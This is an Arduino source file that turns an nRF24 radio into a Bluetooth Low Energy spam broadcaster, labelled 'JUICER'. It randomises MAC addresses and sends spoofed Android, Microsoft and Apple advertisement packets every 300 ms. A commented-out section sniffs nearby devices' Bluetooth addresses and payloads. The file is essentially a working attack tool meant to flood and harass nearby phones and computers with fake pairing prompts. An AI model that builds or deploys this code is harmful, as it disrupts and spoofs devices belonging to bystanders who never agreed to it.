#include <SPI.h>
#include "RF24.h"
#include "BTLE.h"

RF24 radio(15, 4); //10 for CE, 9 for CSN

BTLE btle(&radio);
#include "spam_device.h"
void setup() {
  SPI.begin();
  radio.begin();
  pinMode(5, OUTPUT);
  digitalWrite(5, 1);
  Serial.begin(9600);
  while (!Serial) { }
  Serial.println("NRF24 - JUICER");

  btle.begin("");
  radio.printDetails();
}
void loop() {
  //
  btle.hopChannel();
  btle.Device_TYPE();
  btle.Mac_Address_Rand();
  btle.preparePacket();
//  btle.flag_ble( 0x04);
  android_gen();//    microsoft();   // apple_gen();  //shift_gen();
  btle.transmitPacket();
  delay(300);    // Broadcasting interval
/*
  btle.hopChannel();
  btle.Device_TYPE();
  btle.Mac_Address_Rand();
  btle.preparePacket();
//  btle.flag_ble( 0x04);
  microsoft();   // apple_gen();  //shift_gen();
  btle.transmitPacket();
  delay(300);    // Broadcasting interval
*/                                      
/*
  btle.hopChannel();
  btle.Device_TYPE();
  btle.Mac_Address_Rand();
  btle.preparePacket();
//  btle.flag_ble( 0x04);
  apple_gen();  //shift_gen();
  btle.transmitPacket();
  delay(300);    // Broadcasting interval
*/

// bonus sniff bluetooth address payload
/*
  if (btle.listen()) {
    Serial.println("Got payload: ");
    for (uint8_t i = 0; i < 6; i++)
    {
      Serial.print(btle.buffer.mac[i], HEX);
      Serial.print(" ");
    }

    for (uint8_t i = 0; i < (btle.buffer.pl_size) - 6; i++)
    {
      Serial.print(btle.buffer.payload[i], HEX);
      Serial.print(" ");
    }
  }
*/
}
